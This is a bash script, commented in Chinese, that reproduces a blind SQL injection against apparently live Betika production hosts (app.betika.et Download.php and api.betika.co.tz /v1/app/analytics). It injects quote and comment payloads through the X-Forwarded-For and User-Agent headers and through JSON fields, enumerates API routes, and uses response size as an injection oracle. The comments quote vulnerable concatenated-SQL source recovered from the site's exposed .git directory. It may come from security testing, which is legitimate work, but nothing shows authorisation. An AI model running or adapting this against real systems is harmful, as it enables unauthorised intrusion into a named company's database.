#!/usr/bin/env bash
# Betika /Download.php -> api.betika.co.tz /v1/app/analytics 匿名盲 SQL 注入复现
# 2026-11-12 实测通过（finding_id=275）。直连，限速 <=1.5 req/s。
set -u
DL="http://app.betika.et/Download.php"
API="https://api.betika.co.tz/v1/app/analytics"
CURL="curl -s --noproxy * -m 15"

req() {  # $1=XFF  $2=UA(optional)  $3=label
  local ua="${2:-Mozilla/5.0}"
  local out
  out=$($CURL -o /tmp/_b -w '%{http_code} %{size_download}' \
        -H "X-Forwarded-For: $1" -H "User-Agent: $ua" "$DL")
  printf '%-28s %s  md5=%s\n' "$3" "$out" "$(md5sum /tmp/_b | cut -c1-8)"
  sleep 0.9
}

echo "=== 载体侧（期望：良性 369B 含 Download recorded.；单引号 340B/空体）==="
req 'qa9f3c'      ''   'baseline benign'
req 'qa9f3c"'     ''   'double-quote control'
req "qa9f3c'"     ''   'single-quote'
req "qa9f3c'),("  ''   'quote+paren'
req "qa9f3c'-- -" ''   'quote+comment'
req 'qa9f3c' "qa9f3c'-- -" 'UA injection'

echo
echo "=== 直连上游端点 ==="
post() {  # $1=json  $2=label
  local out
  out=$($CURL -o /tmp/_p -w '%{http_code} %{size_download}' -X POST "$API" \
        -H 'Content-Type: application/json' -d "$1")
  printf '%-28s %s  body=%s\n' "$2" "$out" "$(head -c 60 /tmp/_p)"
  sleep 0.9
}
post '{"user_ip":"qa9f3c","country_id":3,"file_downloaded":"/app-ethiopia-release.apk","user_agent":"qa9f3c"}' 'benign 4 fields'
post '{"user_ip":"qa9f3c'"'"'","country_id":3,"file_downloaded":"/app-ethiopia-release.apk","user_agent":"qa9f3c"}' 'user_ip single-quote'
post '{"user_ip":"qa9f3c","country_id":"abc","file_downloaded":"/app-ethiopia-release.apk","user_agent":"qa9f3c"}' 'country_id type error'
post '{}' 'missing fields (400 gate)'

echo
echo "=== 兄弟路由（确认路由表，别把 404 当无注入）==="
for r in config analytics-v2 zzq9f3c-nonexist version; do
  printf '%-18s ' "/$r"
  $CURL -o /dev/null -w '%{http_code} %{size_download}\n' -X POST "https://api.betika.co.tz/v1/app/$r" \
    -H 'Content-Type: application/json' -d '{}'
  sleep 0.9
done

# 判据：
#   200 / 20B "Download recorded."  -> 写库成功
#   200 / 0B                        -> 写库失败（SQL 元字符、类型错误、超长值共用该分支）
#   400 / {"message":"Include all inputs"} -> 字段存在性门，不落库
# 源码依据（同站 .git 还原）：
#   现网 b257dfe6: $ip = explode(",",getClientIP())[0];
#                  $data=["user_ip"=>$ip,"country_id"=>3,
#                         "file_downloaded"=>"/app-ethiopia-release.apk",
#                         "user_agent"=>$_SERVER['HTTP_USER_AGENT']];
#   旧版 f60004fc: $sql="insert into app_download set ip='".$ip."',file_name='...',
#                        user_agent='".$userAgent."',country_id=1,created=now()";